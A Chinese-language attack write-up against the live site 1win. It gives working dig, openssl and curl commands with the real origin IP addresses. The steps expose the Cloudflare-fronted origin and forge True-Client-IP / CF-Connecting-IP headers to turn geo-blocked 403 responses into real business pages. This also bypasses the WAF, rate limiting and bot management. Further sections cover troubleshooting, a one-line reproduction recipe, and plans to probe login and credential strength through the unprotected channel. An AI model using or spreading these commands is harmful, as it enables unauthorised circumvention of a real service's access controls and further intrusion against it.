# 1win 源站直连 + True-Client-IP 伪造：地区硬封 403 → 200 真实业务页

## 0. 一句话

Cloudflare 前置站点的**真实生产源站直接暴露在公网**（无回源白名单），且源站**无条件采信 `CF-Connecting-IP` / `True-Client-IP`** 作为客户端地区判定依据；`--resolve` 直连源站并伪造该头，可把经 CF 必然 403 的地区硬封路径变成 200 真实业务页，同时使 CF 的 WAF、速率限制、Bot 管理、地区封禁全部失效。

## 1. 源站定位与确权（缺一不可）

```bash
# 1.1 从测试/配套子域拿到源站 A 记录（三个候选：cdn-test / 主域 / 证书 SAN 反查）
dig +short cdn-test.bundlecdn.com @8.8.8.8
# → 82.198.44.15
#   82.198.43.15

# 1.2 证书确权（单域/通配 Let's Encrypt 也算源站，不要只认 Cloudflare Origin CA）
openssl s_client -connect 82.198.43.15:443 -servername cdn-test.bundlecdn.com </dev/null \
  | openssl x509 -noout -subject -issuer -dates
# → subject=CN=*.bundlecdn.com, issuer=Let's Encrypt YR1

# 1.3 裸请求确认 TLS 终结在源站自身（Caddy）
printf 'GET / HTTP/1.0\r\n\r\n' | openssl s_client -quiet -connect 82.198.43.15:443 -servername cdn-test.bundlecdn.com
# → HTTP/1.0 421 Misdirected Request + "421 strict host matching"
# → 响应无 server: cloudflare / cf-ray  ⇒ 确权为源站，不是 CF 边缘
```

## 2. 基线：经 Cloudflare 时地区硬封生效

```bash
curl -sS --noproxy '*' -o /dev/null -w '%{http_code} %{size_download}\n' https://1win.com/us-US
# → 403 / 74099，body 含 data-entry="403"（SPA 403 外壳）
```

## 3. 绕过：直连源站 + 伪造客户端 IP 头

```bash
# 3.1 业务页 403 → 200
curl -sk --noproxy '*' --resolve 1win.com:443:82.198.43.15 \
  -H 'True-Client-IP: 8.8.8.8' -o us.html -w '%{http_code} %{size_download}\n' \
  https://1win.com/us-US
# → 200 / 117625 / content-type: text/html
# → body 含 data-entry="index"，<title> 为业务站标题

# 3.2 因果证据（最关键）：geo 接口的 ip 回显精确等于头值
curl -sk --noproxy '*' --resolve 1win.com:443:82.198.43.15 \
  -H 'CF-Connecting-IP: 77.88.55.88' https://1win.com/api/web/v1/geo
# → {"ip":"77.88.55.88","region":"RU-MOS","appLocaleId":1}
# 无头基线 → {"ip":"<TCP 源地址>","region":"IE","appLocaleId":163}
# ⇒ 同一个接口，region/locale 完全由客户端头决定

# 3.3 横向扩展：此前被地区封的 API 前缀同时解锁
curl -sk --noproxy '*' --resolve 1win.com:443:82.198.43.15 \
  -H 'True-Client-IP: 8.8.8.8' -o /dev/null -w '%{http_code} %{size_download}\n' \
  https://1win.com/api/translations/v1
# → 200 / 117955（无头 403 / 73315）
```

可切换的国家/语言版本：US / RU / BR / SG / NG / NL 等，实测均可按头值切换。

## 4. 判据（三条缺一不可）

1. **源站确权**：直连 IP 的 443 由源站自身 TLS 终结（本例 Caddy + `421 strict host matching`），响应无 `server: cloudflare` / `cf-ray`；
2. **头 → geo 的因果**：同一路径，带头与不带头的 `ip` / `region` / `appLocaleId` 精确随头值变化；
3. **业务效果**：基线 403 的路径在带头后返回 200，且 body 是真实业务页（`data-entry="index"`），不是 403 外壳换个壳。

## 5. 影响（按实际证据分级）

- ✅ 地区硬封（geo-fence）、CF WAF、速率限制、Bot 管理在源站直连信道上**全部失效**；
- ✅ 可按任意国家/语言切换业务版本，为后续登录/下单/凭据强度等验证提供**无边缘防护**的测试面；
- ⚠️ 本条是「绕过访问控制/地理围栏」，**不等于**取得账号或权限，不要写成管理员/用户权限获取。

## 6. 失败 / 误判常见原因

1. **不带 `--resolve`**：请求仍打到 Cloudflare 边缘 → 403，误判「不存在绕过」。
2. **不带 `-k`**：源站证书与域名不匹配或已过期（本实例 `*.1win.com` 证书 2026-11-11 到期）→ TLS 失败。
3. **走环境代理**：`code=000` / TLS EOF，假阴性；必须 `--noproxy '*'`。
4. **只试一个源站 IP**：`82.198.43.15` 与 `82.198.44.15` 等效，两个都试。
5. **用 `curl` 默认 UA**：部分路径按 UA 分流，带浏览器 UA 更稳。
6. **把「无头也是 200」当成功**：必须先取无头基线（403），否则无法证明绕过。

## 7. 与既有负面情报的关系（重要，务必先读）

历史结论「1win 地区硬封无法用 CF-IPCountry / XFF / Cookie 伪造绕过」**只在 Cloudflare 边缘信道上成立**——CF 会剥离/覆盖客户端自带的这些头，且 `/api/web/v1/geo` 的 ip 回显在边缘侧由 TCP 源地址派生。

一旦经 `--resolve` 直连**真实源站**，源站不做任何来源校验，直接采信 `CF-Connecting-IP` / `True-Client-IP`。两条结论不矛盾：

> 先判「打的是 CF 边缘还是源站」。边缘侧头部伪造无效 ≠ 源站侧无效。

## 8. 一句话复现

`dig` 拿源站 A 记录 → `openssl` 确权（非 CF 证书 + 421 strict host matching）→ 记无头 403 基线 → `curl --resolve <域>:443:<源站IP> -k -H 'True-Client-IP: 8.8.8.8' https://<域>/us-US` → 200 真实业务页 + `/api/web/v1/geo` 回显该头 IP。